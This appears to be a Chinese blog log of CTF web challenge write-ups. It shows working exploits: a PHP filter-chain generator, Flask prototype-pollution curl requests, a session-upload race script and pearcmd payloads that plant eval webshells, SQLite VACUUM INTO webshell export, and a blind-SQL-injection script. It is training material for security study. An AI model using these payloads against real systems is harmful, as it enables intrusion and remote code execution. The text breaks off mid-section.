	'j' => 'convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|convert.iconv.CP950.UTF16',
    'k' => 'convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2',
    'l' => 'convert.iconv.CP-AR.UTF16|convert.iconv.8859_4.BIG5HKSCS|convert.iconv.MSCP1361.UTF-32LE|convert.iconv.IBM932.UCS-2BE',
    'm' => 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM921.NAPLPS|convert.iconv.CP1163.CSA_T500|convert.iconv.UCS-2.MSCP949',
    'n' => 'convert.iconv.ISO88594.UTF16|convert.iconv.IBM5347.UCS4|convert.iconv.UTF32BE.MS936|convert.iconv.OSF00010004.T.61',
    'o' => 'convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UCS-4LE.OSF05010001|convert.iconv.IBM912.UTF-16LE',
    'p' => 'convert.iconv.IBM891.CSUNICODE|convert.iconv.ISO8859-14.ISO6937|convert.iconv.BIG-FIVE.UCS-4',
    'q' => 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.GBK.CP932|convert.iconv.BIG5.UCS2',
    'r' => 'convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90|convert.iconv.ISO-IR-99.UCS-2BE|convert.iconv.L4.OSF00010101',
    's' => 'convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90',
    't' => 'convert.iconv.864.UTF32|convert.iconv.IBM912.NAPLPS',
    'u' => 'convert.iconv.CP1162.UTF32|convert.iconv.L4.T.61',
    'v' => 'convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT|convert.iconv.ISO_6937-2:1983.R9|convert.iconv.OSF00010005.IBM-932',
    'w' => 'convert.iconv.MAC.UTF16|convert.iconv.L8.UTF16BE',
    'x' => 'convert.iconv.CP-AR.UTF16|convert.iconv.8859_4.BIG5HKSCS',
    'y' => 'convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT',
    'z' => 'convert.iconv.865.UTF16|convert.iconv.CP901.ISO6937',
);

$filters = "convert.base64-encode|";
# make sure to get rid of any equal signs in both the string we just generated and the rest of the file
$filters .= "convert.iconv.UTF8.UTF7|";

foreach (str_split(strrev($base64_payload)) as $c) {
    $filters .= $conversions[$c] . "|";
    $filters .= "convert.base64-decode|";
    $filters .= "convert.base64-encode|";
    $filters .= "convert.iconv.UTF8.UTF7|";
}

$filters .= "convert.base64-decode";

$final_payload = "php://filter/{$filters}/resource=/etc/passwd";
echo($final_payload);
```

即可获得flag。

# 2026.4.16 ctfshow单身杯_ez_inject

根据提示，登陆或者注册路由存在污染，由于是flask，所以应该是python原型链污染，猜测后端代码为：

```python
from flask import *
import os
app = Flask(__name__)
app.config['SECRET_KEY'] = 'meteorkai'

class test:
    def __init__(self):
        pass

def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

print(app.config['SECRET_KEY'])
instance = test()
payload = {
    "__init__":{
        "__globals__":{
            "app":{
                "config":{
                    "SECRET_KEY":"shuaige"
                }
            }
        }
    }
}
merge(payload, instance)

print(app.config['SECRET_KEY'])
```

payload如下：

```python
curl -is -X POST 'http://e947e786-4a39-413f-9c35-2c92e54bb132.challenge.ctf.show/register' \
  -H 'Content-Type: application/json' \
  --data '{"username":"1231b","password":"aaaa","__init__":{"__globals__":{"app":{"_static_folder":"/"}}}}'
```

把static污染成/

访问/static/flag即可获得flag

# 2026.4.17 ctfshow西瓜杯_CodeInject

访问后显示源码

```php
<?php

#Author: h1xa

error_reporting(0);
show_source(__FILE__);

eval("var_dump((Object)$_POST[1]);");
```

可传参1=a);闭合然后再跟指令。

直接1=a);system(“cat /000f1ag.txt”);?>即可。

# 2026.4.17 ctfshow西瓜杯Ezzz_php

访问，显示源代码：

```php
<?php
highlight_file(__FILE__);
error_reporting(0);
function substrstr($data)
{
    $start = mb_strpos($data, "[");
    $end = mb_strpos($data, "]");
    return mb_substr($data, $start + 1, $end - 1 - $start);
}
class read_file{
    public $start;
    public $filename="/etc/passwd";
    public function __construct($start){
        $this->start=$start;
    }
    public function __destruct(){
        if($this->start == "gxngxngxn"){
           echo 'What you are reading is:'.file_get_contents($this->filename);
        }
    }
}
if(isset($_GET['start'])){
    $readfile = new read_file($_GET['start']);
    $read=isset($_GET['read'])?$_GET['read']:"I_want_to_Read_flag";
    if(preg_match("/\[|\]/i", $_GET['read'])){
        die("NONONO!!!");
    }
    $ctf = substrstr($read."[".serialize($readfile)."]");
    unserialize($ctf);
}else{
    echo "Start_Funny_CTF!!!";
}
```

参考连接：[Web-逃跑大师–第二届黄河流域公安院校网络空间安全技能邀请赛_web 题目描述: ‘逃’出生天?-CSDN博客](https://blog.csdn.net/Sa1nZen/article/details/139046383)

```
2. mb_substr和mb_strpos函数漏洞
mb_strpos() 和 mb_substr() 是 PHP 中用于处理多字节字符的函数，专门用于处理 UTF-8 或其他多字节编码的字符串。
(1)mb_strpos: 用于查找一个字符串在另一个字符串中第一次出现的位置（索引），返回结果是该子字符串第一次出现的位置（索引）。
mb_strpos(string $haystack, string $needle, int $offset = 0, string $encoding = null): int|false
    $haystack：要在其中搜索子字符串的源字符串。
    $needle：要搜索的子字符串。
    $offset（可选）：从哪个位置开始搜索，默认为 0。
    $encoding（可选）：要使用的字符编码，默认为内部字符编码。

(2)mb_substr: 用于获取一个字符串的子串，返回结果是指定位置和长度的子字符串。
mb_substr(string $string, int $start, int $length = null, string $encoding = null): string|false
    $string：要截取的原始字符串。
    $start：截取的起始位置。如果是负数，则表示从末尾开始计数。
    $length（可选）：要截取的长度。如果未指定，则默认截取至字符串的末尾。
    $encoding（可选）：要使用的字符编码，默认为内部字符编码。

当以 \xF0 开头的字节序列出现在 UTF-8 编码中时，通常表示一个四字节的 Unicode 字符。这是因为 UTF-8 编码规范定义了以 \xF0 开头的字节序列用于编码较大的 Unicode 字符。
不符合4位的规则的话，mb_substr和mb_strpos执行存在差异：
(1)mb_strpos遇到\xF0时，会把无效字节先前的字节视为一个字符，然后从无效字节重新开始解析
mb_strpos("\xf0\x9fAAA<BB", '<'); #返回4 \xf0\x9f视作是一个字节，从A开始变为无效字节 #A为\x41  上述字符串其认为是7个字节

(2)mb_substr遇到\xF0时，会把无效字节当做四字节Unicode字符的一部分，然后继续解析
mb_substr("\xf0\x9fAAA<BB", 0, 4); #"\xf0\x9fAAA<B" \xf0\x9fAA视作一个字符 上述字符串其认为是5个字节

结论：mb_strpos相对于mb_substr来说，可以把索引值向后移动

所以：
每发送一个%f0abc，mb_strpos认为是4个字节，mb_substr认为是1个字节，相差3个字节
每发送一个%f0%9fab,mb_strpos认为是3个字节，mb_substr认为是1个字节，相差2个字节
每发送一个%f0%9f%9fa,mb_strpos认为是2个字节，mb_substr认为是1个字节，相差1个字节
```

实现读取任意文件，接下来要rce，参考[【翻译】从设置字符集到RCE：利用 GLIBC 攻击 PHP 引擎（篇一）-先知社区](https://xz.aliyun.com/news/14127)

即可获得flag

# 2026.4.18 ctfshow元旦水友赛easy_include

题目源码如下：

```php
<?php

function waf($path){
    $path = str_replace(".","",$path);
    return preg_match("/^[a-z]+/",$path);
}

if(waf($_POST[1])){
    include "file://".$_POST[1];
}
```

禁止点号，并且必须用字母开头

可以用1=localhost/etc/passwd成功读取。

### 方法一，session临时文件包含

由于cookie中存在phpsessid，所以开启了session。

`php中上传文件时，如果 POST 中带：PHP_SESSION_UPLOAD_PROGRESS=xxx，则会自动把xxx写入/tmp/sess_<PHPSESSID>。`

所以可以条件竞争来临时文件包含，脚本如下：

```python
import requests
import io
import threading

url = "http://ddb8fd68-06c8-467f-89b3-6f5be7095d12.challenge.ctf.show/"
session_id = "awa"

def write(session):
    filebytes = io.BytesIO(b'a' * 1024 * 50)
    while True:
        res = session.post(url,
                           data={
                               'PHP_SESSION_UPLOAD_PROGRESS': "<?php eval($_POST[2]);?>"
                           },
                           cookies={
                               'PHPSESSID': session_id
                           },
                           files={
                               'file': ('awa.jpg', filebytes)
                           }
                           )

def read(session):
    while True:
        res = session.post(url,
                           data={
                               "1": "localhost/tmp/sess_" + session_id,
                               "2": "file_put_contents('/var/www/html/awa.php' , '<?php eval($_POST[3]);?>');"

                           },
                           cookies={
                               "PHPSESSID": session_id
                           }
                           )
        res2 = session.get("http://ddb8fd68-06c8-467f-89b3-6f5be7095d12.challenge.ctf.show//awa.php")
        if res2.status_code == 200:
            print("成功写入一句话！")
        else:
            print("Retry")

if __name__ == "__main__":
    evnet = threading.Event()
    with requests.session() as session:
        for i in range(5):
            threading.Thread(target=write, args=(session,)).start()
        for i in range(5):
            threading.Thread(target=read, args=(session,)).start()
    evnet.set()
```

### 方法二，pear

参考[Docker PHP裸文件本地包含综述 - 跳跳糖](https://tttang.com/archive/1312/#toc_0x06-pearcmdphp)

第一次先建立木马文件

get传

```
/?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=@eval($_POST[2]);?>+/tmp/awa.php
```

post传

```
1=localhost/usr/local/lib/php/pearcmd.php
```

第二次包含木马文件并获得flag

post传

```
1=localhost/tmp/cmd.php&2=system('tac /flag_is_here.txt');
```

# 2026.4.19 元旦水友赛easy_web

源码如下：

```php
<?php
// 设置HTTP头，启用错误报告但禁用显示（error_reporting(0)隐藏所有错误）
header('Content-Type:text/html;charset=utf-8');
error_reporting(0);

/**
 * 第一个过滤函数：检查输入数组的所有值是否包含字母（大小写）
 * @param array $Chu0 待检查的数组（比如$_REQUEST）
 * 如果任何值包含字母，则输出"waf1"并退出程序
 */
function waf1($Chu0){
    foreach ($Chu0 as $name => $value) {
        if(preg_match('/[a-z]/i', $value)){   // 正则匹配任意字母（不区分大小写）
            exit("waf1");
        }
    }
}

/**
 * 第二个过滤函数：检查字符串是否包含"show"（不区分大小写）
 * @param string $Chu0 待检查的字符串（比如QUERY_STRING）
 * 如果包含"show"，则输出"waf2"并退出
 */
function waf2($Chu0){
    if(preg_match('/show/i', $Chu0))
        exit("waf2");
}

/**
 * 对参数$a进行复杂的检查，用于file_put_contents路径过滤
 * @param string $a 用户输入的name参数（将用作文件名）
 * @return bool 返回true表示阻止写入，false表示允许写入
 *
 * 功能：
 * - 统计字符串中'base64'出现的次数，必须恰好出现1次
 * - 不能包含以下危险协议/关键词：ucs-2, phar, data, input, zip, flag, %
 * - 如果base64出现次数≠1或包含危险关键词，返回true（阻止写入）
 */
function waf_in_waf_php($a){
    $count = substr_count($a,'base64');      // 计算"base64"出现的次数
    echo "hinthinthint,base64喔"."<br>";     // 提示信息，告诉用户要用base64
    if($count!=1){
        return True;                          // 次数不是1就拦截
    }
    // 检查是否包含危险协议/关键词（不区分大小写）
    if (preg_match('/ucs-2|phar|data|input|zip|flag|\%/i',$a)){
        return True;                          // 包含则拦截
    }else{
        return false;                         // 通过检查，允许写入
    }
}

/**
 * 类ctf：反序列化时会触发__wakeup()抛出异常，但__destruct()在对象销毁时调用
 * 关键点：__destruct中调用 $this->h1->nonono($this->h2)
 */
class ctf{
    public $h1;
    public $h2;

    // 反序列化时自动调用，抛出异常会中断程序，但注意异常可能在销毁前抛出
    public function __wakeup(){
        throw new Exception("fastfast");
    }

    // 对象销毁时自动调用（例如脚本结束或变量被覆盖）
    public function __destruct()
    {
        $this->h1->nonono($this->h2);    // 调用h1对象的nonono方法，参数为h2
    }
}

/**
 * 类show：当调用不存在的方法时会触发__call
 * 检查参数$args[0][0][2]中是否包含"ctf"字符串
 */
class show{
    // $name: 调用的方法名，$args: 参数数组
    public function __call($name,$args){
        // $args[0] 是第一个参数，[0][2]表示第一个参数的第一个元素的第三个字符？实际是三维数组
        // 这里检查的是 $args[0][0][2] 是否包含"ctf"（很奇怪的索引，可能是故意设计）
        if(preg_match('/ctf/i',$args[0][0][2])){
            echo "gogogo";
        }
    }
}

/**
 * 类Chu0_write：核心危险类，包含文件写入和代码执行功能
 * 属性：chu0, chu1, cmd
 */
class Chu0_write{
    public $chu0;
    public $chu1;
    public $cmd;

    // 构造函数初始化chu0为字符串'xiuxiuxiu'
    public function __construct(){
        $this->chu0 = 'xiuxiuxiu';
    }

    /**
     * 当对象被当作字符串使用时（如echo $obj）自动调用
     * 包含文件写入和eval执行的核心逻辑
     */
    public function __toString(){
        echo "__toString"."<br>";   // 调试输出
        // 关键条件：chu0 必须全等于 chu1（值和类型都相同）
        if ($this->chu0===$this->chu1){
            // 拼接内容，开头固定为'ctfshowshowshowwww'，后面加上GET参数chu0
            $content='ctfshowshowshowwww'.$_GET['chu0'];

            // 检查文件名（GET['name']）是否通过waf_in_waf_php过滤
            if (!waf_in_waf_php($_GET['name'])){
                // 通过则写入文件：文件名 = $_GET['name'] . ".txt"，内容为$content
                file_put_contents($_GET['name'].".txt",$content);
            }else{
                echo "绕一下吧孩子";   // 未通过则提示
            }

            // 读取'ctfw.txt'文件内容到$tmp
            $tmp = file_get_contents('ctfw.txt');
            echo $tmp."<br>";   // 输出文件内容

            // 对GET['cmd']进行严格过滤：不能包含 f,l,a,g,x,*,?, [, ], 空格, ', <, >, %
            if (!preg_match("/f|l|a|g|x|\*|\?|\[|\]| |\'|\<|\>|\%/i",$_GET['cmd'])){
                // 执行：$tmp($_GET['cmd']) ，即把$tmp当作函数名，参数为cmd
                eval($tmp($_GET['cmd']));
            }else{
                echo "waf!";
            }

            // 最后清空ctfw.txt文件
            file_put_contents("ctfw.txt","");
        }
        return "Go on";   // 无论是否进入if，都返回这个字符串
    }
}

// 主程序入口
if (!$_GET['show_show.show']){
    // 如果没有传入参数show_show.show，则显示源代码
    echo "开胃小菜，就让我成为签到题叭";
    highlight_file(__FILE__);
}else{
    // 有参数时，启动过滤流程
    echo "WAF,启动！";

    // 第一层：对$_REQUEST（包含GET/POST/COOKIE）每个值检查是否含字母
    waf1($_REQUEST);

    // 第二层：对QUERY_STRING（原始查询字符串）检查是否含"show"
    waf2($_SERVER['QUERY_STRING']);

    // 第三层：检查反序列化字符串是否以"O:"或"a:"开头后跟数字（对象或数组格式）
    // 注意：^[Oa]:[\d] 匹配 O:数字 或 a:数字 开头的字符串
    if (!preg_match('/^[Oa]:[\d]/i', $_GET['show_show.show'])){
        // 不匹配则进行反序列化
        unserialize($_GET['show_show.show']);
    }else{
        echo "被waf啦";
    }
}
```

提示为：**php版本为5.5.9**

这个版本可以绕过wakeup

这题的关键是三段：

1. 进入 `unserialize($_GET['show_show.show'])`
2. 通过 POP 链触发 `Chu0_write::__toString()`
3. 写出 `system` 到 `ctfw.txt`，再执行 `system('env')`，从环境变量里拿 `FLAG`

首先需要知道php的几个特性：

```
1.如果直接传?show_show.show=1，php会将其变成show_show_show=1，但只要传show[show.show=1就行了，将[变成_后就不会再将.变成_
```

```
2.$_REQUEST，当 GET 和 POST 有相同的变量时，优先匹配 POST 的变量，用来绕过waf1
```

接下来绕过waf2，只需要对参数进行url编码就可以了。

反序列化前还有一层：

```php
if (!preg_match('/^[Oa]:[\d]/i',$_GET['show_show.show'])){
    unserialize($_GET['show_show.show']);
}
```

不能直接以 `O:...` 或 `a:...` 开头。

这里用 `ArrayObject` 的 `C:` 序列化格式绕过：

```
C:11:"ArrayObject":...
```

这样既能 `unserialize`，又不匹配 `^O:` / `^a:`。

Pop链如下：

```
ctf::__destruct()
-> $this->h1->nonono($this->h2)
-> show::__call($name, $args)
-> preg_match('/ctf/i', $args[0][0][2])
-> Chu0_write::__toString()
```

exp如下：

```php
$a = new ctf();
$a->h1 = new show();

$b = new Chu0_write();
$b->chu1 = &$b->chu0;

$a->h2 = array(array('', '', $b));
```

接下来还需要绕过拼接。

在 `__toString()` 里：

```php
$content='ctfshowshowshowwww'.$_GET['chu0'];
if (!waf_in_waf_php($_GET['name'])){
    file_put_contents($_GET['name'].".txt",$content);
}
$tmp = file_get_contents('ctfw.txt');
eval($tmp($_GET['cmd']));
```

目标是让：

```php
$tmp === "system"
```

但写入文件时前面会强行拼上：

```
ctfshowshowshowwww
```

因此不能直接写 `system`，而要利用 `php://filter` 做“去杂”。

payload:

```
php://filter/convert.quoted-printable-decode/convert.iconv.utf-16.utf-8/convert.base64-decode/resource=ctfw
```

执行env指令成功获取flag

# 2026.4.20 [CISCN 2023 华北]ez_date

题目源码如下：

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
class date{
    public $a;
    public $b;
    public $file;
    public function __wakeup()
    {
        if(is_array($this->a)||is_array($this->b)){
            die('no array');
        }
        if( ($this->a !== $this->b) && (md5($this->a) === md5($this->b)) && (sha1($this->a)=== sha1($this->b)) ){
            $content=date($this->file);
            $uuid=uniqid().'.txt';
            file_put_contents($uuid,$content);
            $data=preg_replace('/((\s)*(\n)+(\s)*)/i','',file_get_contents($uuid));
            echo file_get_contents($data);
        }
        else{
            die();
        }
    }
}

unserialize(base64_decode($_GET['code']));
```

首先不能用数组绕过md5，但可以令a=1，b=’1’，这样绕过。

date会将flag变成**fThursdaypm11**,可以用/f\l\a\g来绕过。

然后就能获取flag了。

# 2026.5.10 ACTF Real DLsite

题目附件给出了dockerfile，让ai辅助审计一下，可知：

```bash
先看附件 Dockerfile，可以得到题目的核心结构：
/ 是一个老 PHP 文件下载站
/new 是 go-drive v0.12.0
/ancient 是 Python CGI
存在一个 SUID root 程序 /usr/sbin/StorageBox
root 的 cron 每 5 分钟会执行一次：
APP_SECRET="$(cat /run/secrets/www)" exec su -s /bin/bash -p www-data -c 'StorageBox put /var/www/html/db.sqlite'
同时还能看出几个关键限制：
PHP-FPM 和 go-drive 都经过 no_priv
即 NoNewPrivs=1
PHP 开了 open_basedir
还禁了很多危险函数
第一眼会很容易把思路放到：
拿到 www-data
泄露 APP_SECRET
利用 StorageBox 的 put/get 和竞态拿 root 目录里的 flag
```

访问[http://web-0f6468c0da.adworld.xctf.org.cn/manage?p=/，发现不需要要输入密码就可以进入后台（也就是密码为空），发现是sql控制台。](http://web-0f6468c0da.adworld.xctf.org.cn/manage?p=/%EF%BC%8C%E5%8F%91%E7%8E%B0%E4%B8%8D%E9%9C%80%E8%A6%81%E8%A6%81%E8%BE%93%E5%85%A5%E5%AF%86%E7%A0%81%E5%B0%B1%E5%8F%AF%E4%BB%A5%E8%BF%9B%E5%85%A5%E5%90%8E%E5%8F%B0%EF%BC%88%E4%B9%9F%E5%B0%B1%E6%98%AF%E5%AF%86%E7%A0%81%E4%B8%BA%E7%A9%BA%EF%BC%89%EF%BC%8C%E5%8F%91%E7%8E%B0%E6%98%AFsql%E6%8E%A7%E5%88%B6%E5%8F%B0%E3%80%82)

![2](https://lunereal.1kal0vic.top/2026/04/01/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98/Users\30882\Desktop\个人博客\source\images\img\每日一题\2.png)

数据库版本为SQLite，支持`VACUUM INTO "/path/to/file"`

SQLite插入木马文件，指令如下；

```python
curl -is \\
  --data-urlencode 'manage=' \
  --data-urlencode 'namei=/shellseed' \
  --data-urlencode 'typei=x' \
  --data-urlencode 'valuei=<?php eval($_POST[1]);?>' \
  --data-urlencode 'qi=1' \
  'http://web-0f6468c0da.adworld.xctf.org.cn//manage?p=/'
```

然后导出，指令如下：

```bash
curl -is \rl -is \
  --data-urlencode 'manage=' \
  --data-urlencode 'sql=VACUUM INTO "/var/www/html/dl/p5.php"' \
  'http://web-0f6468c0da.adworld.xctf.org.cn/manage?p=/'
```

访问<http://web-0f6468c0da.adworld.xctf.org.cn/view?p=/p5.php>

![3](https://lunereal.1kal0vic.top/2026/04/01/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98/Users\30882\Desktop\个人博客\source\images\img\每日一题\3.png)

rce成功。

确定环境情况

![4](https://lunereal.1kal0vic.top/2026/04/01/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98/Users\30882\Desktop\个人博客\source\images\img\每日一题\4.png)

发现

- `open_basedir` 只允许读 `/var/www/html`、`/tmp`、`/app/data/local/test`
- `exec/system/proc_open/copy/rename/symlink/...` 等被禁用
- `FFI` 也不能直接用

查看tmp目录

```bash
1=echo json_encode(scandir("/tmp"));
```

返回[“.”,”..”,”go-drive-bootstrap.log”,”loot”,”preload.php”,”supervisord.log”]

查看loot目录

```bash
1=echo json_encode(scandir("/tmp/loot"));
```

返回[“.”,”..”,”err”,”flag”,”root”,”www”]

查看/tmp/loot/flag

```bash
echo file_get_contents('/tmp/loot/flag');
```

获得flag

# 2026.5.11 ACTF 12307

比赛时这是小登做的，我现在复现下

题目给出了源代码。

dockerfile中

```bash
COPY --chmod=0600 --chown=root:root flag /flag
```

flag在根目录，需要root权限才能读取，因此需要提权，dockerfile中还写了：

```bash
chown root:root /usr/bin/base64
chmod 4755 /usr/bin/base64
```

可以用base64 来suid提权，所以接下来只需要rce就行了。

继续审计，重点找命令执行，在`services/print_spooler/worker.py`找到以下代码：

```python
program = str(ticket.get("driverProgram", ""))
argument = str(ticket.get("driverArgument", ""))
accepted = route.get("acceptedPrograms")
if not isinstance(accepted, list) or program not in
[str(item) for item in accepted]:
    publish(ticket_id, "review")
    return
value = run_driver(program, argument)
publish(ticket_id, "ready", value)
```

worker 会从 ticket 中取：

- driverProgram
- driverArgument

然后检查 program 是否在当前 profile 的acceptedPrograms 白名单里，通过后调用 run_driver(program, argument)。

同时，同文件的run_driver()

```python
def run_driver(program, argument):
    if not program.startswith(os.path.join("/", "usr",
"bin", "")):
        return ""
    if not argument.startswith(os.path.join("/", "")):
        return ""
```

只能执行 /usr/bin/ 目录下的程序，且必须是绝对路径格式。

同时，worker.py里面

```python
profile = str(ticket.get("driverProfile", ""))
route = device_map().get(profile)
...
accepted = route.get("acceptedPrograms")
if not isinstance(accepted, list) or program not in
[str(item) for item in accepted]:
    publish(ticket_id, "review")
    return
```

而 device_map() 来自 SPOOL_HOME/device-map.json

```python
def device_map():
    return safe_json(read_text("device-map.json"), {})
or {}
```

这个文件是在 Dockerfile 的 /start.sh 里生成的：

```bash
cat > /run/rail-spool/device-map.json <<'MAP'
{
  "profile-delta-closeout": {"codec":"settlement-
filter","acceptedPrograms":["/usr/bin/base64"]},
  "profile-north-closeout": {"codec":"settlement-
filter","acceptedPrograms":["/usr/bin/printf"]},
  "profile-baggage-preview": {"codec":"settlement-
filter","acceptedPrograms":["/usr/bin/printf"]}
}
MAP
```

因此最关键的目标就是让流程走到：

- station = `HGH`
- device = `PR-HGH-042`
- profile = `profile-delta-closeout`
- `driverProgram = /usr/bin/base64`
- `driverArgument = /flag`

继续查看代码

`services/station_portal/app.py`：

```python
def fare_scope_expression(scope):
    if scope.get("mode") == "legacy-rank":
        return str(scope.get("expr", "ticket_no"))[:240]
```

然后直接拼接到了sql

```python
sql = (
    "SELECT ticket_no,station_code,status FROM ticket_index "
    "WHERE station_code IN (%s,'BJP') "
    f"ORDER BY {scope} LIMIT 1"
)
```

`services/station_portal/app.py`中:

```python
expected_digest = claim_digest(order_id, train_id, station_code, ticket_no, claim_salt)
expected_proof = claim_proof(order_id, train_id, station_code, ticket_no, claim_salt, claim_digest)
if artifact["claim_digest"] != expected_digest or submitted_proof != expected_proof:
    send_json(self, 409, {"error": "binding_review"})
```

`adjust_ticket` 需要合法 `claimProof`，所以必须先盲取这个订单对应的 `claim_salt`。

继续审计，发现json解析差异漏洞，这是后续的关键

`services/receipt_signer/app.py`中：

```python
public_view = json.loads(payload_text, object_pairs_hook=first_wins_object)
render_view = json.loads(payload_text)
```

校验只看 `public_view`，但真正渲染使用的是 `render_view`。前者同名key取第一个，后者是取最后一个

接下来正式开始做题。

**第一步，建立乘客会话并拿到 waitlist channel**

首先点击cotinue，然后

```bash
POST /api/mobile/orders/hold
{"trainId":"G7608","seatClass":"business","holdMode":"waitlist"}
```

它会自动补完 session continuation，并返回：

- `passenger_session`
- `waitlist_session`

**第二步，创建 waitlisted 订单**

```bash
POST /api/mobile/orders
{"trainId":"G7608","seatClass":"business","passenger":"ctf-player"}
```

拿到`orderId：OILQJUUU8SU`

**第三步，用 ORDER BY 盲注拿** **`claim_salt`**

因为 `adjust_ticket` 需要合法 `claimProof`，我们必须先盲取 `station_claim_artifacts.claim_salt`。

这里利用 `fare reprice` 的响应 bucket 作为 oracle：

- 如果排序第一条是 `BJP` 记录，则返回 `north-window`
- 如果排序第一条是 `HGH` 记录，则返回 `local-window`

所以可以构造：

```
IF((condition), station_code='BJP', station_code='HGH')
```

再据 bucket 判断 `condition` 真伪。

例如：

```sql
IF((SELECT ASCII(SUBSTRING(claim_salt,1,1)) FROM station_claim_artifacts WHERE order_id='OILQJUUU8SU')>80,
   station_code='BJP',
   station_code='HGH')
```

二分时要注意：我们判断的是 `ASCII(...) > mid`，最后字符应取 最后一个为真的 mid + 1。

脚本如下：

```python
#!/usr/bin/env python3
 import json
 import subprocess
 import hashlib

 BASE = "http://web-1e0842a2f3.adworld.xctf.org.cn"
 COOKIE = "cookies.txt"

 ORDER_ID = "OILQJUUU8SU"          # 目标 waitlisted 订单
 TRAIN_ID = "G7608"
 STATION = "HGH"
 TICKET_NO = "T-HGH-7608-019"

 def post_json(path, data):
     out = subprocess.check_output([
         "curl", "-sS",
         "-b", COOKIE, "-c", COOKIE,
         "-H", "Content-Type: application/json",
         "-X", "POST", BASE + path,
         "--data", json.dumps(data, separators=(",",
 ":"))
     ], text=True)
     return json.loads(out)

 def bucket(expr: str) -> str:
     j = post_json("/api/desk/fares/reprice", {
         "stationCode": "HGH",
         "amount": 1,
         "tariffScope": {
             "mode": "legacy-rank",
             "expr": expr
         }
     })
     return j["quote"]["bucket"]

 def oracle(cond: str) -> bool:
     # True -> local-window, False -> north-window
     expr =
 f"IF(({cond}),station_code='BJP',station_code='HGH')"
     return bucket(expr) == "local-window"

 def leak_char(pos: int) -> str:
     lo, hi = 32, 126
     while lo < hi:
         mid = (lo + hi + 1) // 2
         cond = (
             f"(SELECT ASCII(SUBSTRING(claim_salt,
 {pos},1)) "
             f"FROM station_claim_artifacts WHERE
 order_id='{ORDER_ID}')>{mid}"
         )
         if oracle(cond):
             lo = mid
         else:
             hi = mid - 1
     return chr(lo + 1)   # 注意这里要 +1

 def leak_salt(length=9) -> str:
     out = ""
     for i in range(1, length + 1):
         ch = leak_char(i)
         out += ch
         print(f"[{i}] {out!r}")
     return out

 def calc_claim_proof(order_id, train_id, station_code,
 ticket_no, salt):
     digest = hashlib.sha256(
         f"{order_id}|{train_id}|{station_code}|
 {ticket_no}|{salt}".encode()
     ).hexdigest()
     return f"CP-{salt}-{digest[:12]}"

 if __name__ == "__main__":
     salt = leak_salt(9)
     print("[+] claim_salt =", salt)

     # 可选校验
     check = oracle(
         f"(SELECT claim_salt FROM
 station_claim_artifacts "
         f"WHERE order_id='{ORDER_ID}')='{salt}'"
     )
     print("[+] validation =", check)

     proof = calc_claim_proof(ORDER_ID, TRAIN_ID,
 STATION, TICKET_NO, salt)
     print("[+] claimProof =", proof)
```

本次盲出的结果：

claim_salt = RS095N5W8

于是：

sha256(“OILQJUUU8SU|G7608|HGH|T-HGH-7608-019|RS095N5W8”)

得到 digest 前 12 位后，拼出：

claimProof = CP-RS095N5W8-3762bdb19494

**第四步，插入合法 adjustment，并编译到 settlement 状态**

提交：

```
POST /api/desk/tickets/adjust
```

参数：

- `ticketNo = T-HGH-7608-019`
- `claimProof = CP-RS095N5W8-3762bdb19494`
- `memo = 上述符合 HGH policy 的 JSON`

本次成功返回：

```
{"status":"adjustment_recorded", ...}
```

然后触发：

```bash
POST /api/corporate/imports/relay
body：
{
  "stationCode":"HGH",
  "adapter":"station-desk-ledger",
  "target":"rail-mesh://desk/ledger?orderId=OILQJUUU8SU&stationCode=HGH",
  "payload":"compile"
}
```

这样会把订单推进到：

- `sampled = 1`
- `batch_open = 1`
- `renderer_profile = folio-grid-27`

**第五步，注入 trusted lane / board profile / JWKS**

先写一条 notice：

```
POST /api/desk/notices
```

`proxyHint` 内容：

```python
X-Desk-Lane: delta-window-27
X-Board-Window: seat-window-e27
X-Desk-Key-Id: POL-HGH-TRUSTED
X-Desk-Key: delta-window-27
```

再触发：

```
POST /api/corporate/imports/relay
```

body：

```json
{
  "stationCode":"HGH",
  "adapter":"station-partner-feed",
  "target":"rail-mesh://partner/feed?stationCode=HGH",
  "payload":"feed"
}
```

这样 signer lane、board profile、partner jwks 都会就位。

第六步，建立 WebSocket boarding channel，拿 `ledgerRef`

连接：

```
GET /api/connect/boarding?stationCode=HGH
```

用 `waitlist_session` 作为 cookie，按顺序发三条消息：

1. `boarding.hello`
2. `boarding.bind`
3. `boarding.confirm`

返回：

```json
{
  "event":"boarding.confirmed",
  "orderId":"OILQJUUU8SU",
  "stationCode":"HGH",
  "ledgerRef":"8fb597e6e032cfeeafc49962",
  "expiresIn":90
}
```

于是拿到：

```
ledgerRef = 8fb597e6e032cfeeafc49962
```

第七步，创建 batch，伪造 trusted receipt

先建一个 deferred reconciliation batch：

POST /api/corporate/reconciliation

使用模板：

Reconciliation

然后用已知 trusted key：

- `kid = POL-HGH-TRUSTED`
- `key = e94c0a8d-12307-hgh-trusted`

构造 HS256 `carrierSeal`。

payload 中前后放置重复 key：

```json
{
  "batchId":"...",
  "orderId":"...",
  "stationCode":"HGH",
  "templateDigest":"...",
  "routeName":"delta-window-27",
  "ledgerRef":"8fb597e6e032cfeeafc49962",
  "printProfile":"counter-copy",
  "printer":"thermal-standard",
  "prefix":"reconciliation",
  "cell":"receipt",
  "printProfile":"clearing-batch",
  "printer":"line-printer",
  "driverProgram":"/usr/bin/base64",
  "driverArgument":"/flag"
}
```

然后调用：

```
POST /api/corporate/receipts/prepare
```

并带：

```
"trustLevel":["settlement"]
```

本次成功返回：

```json
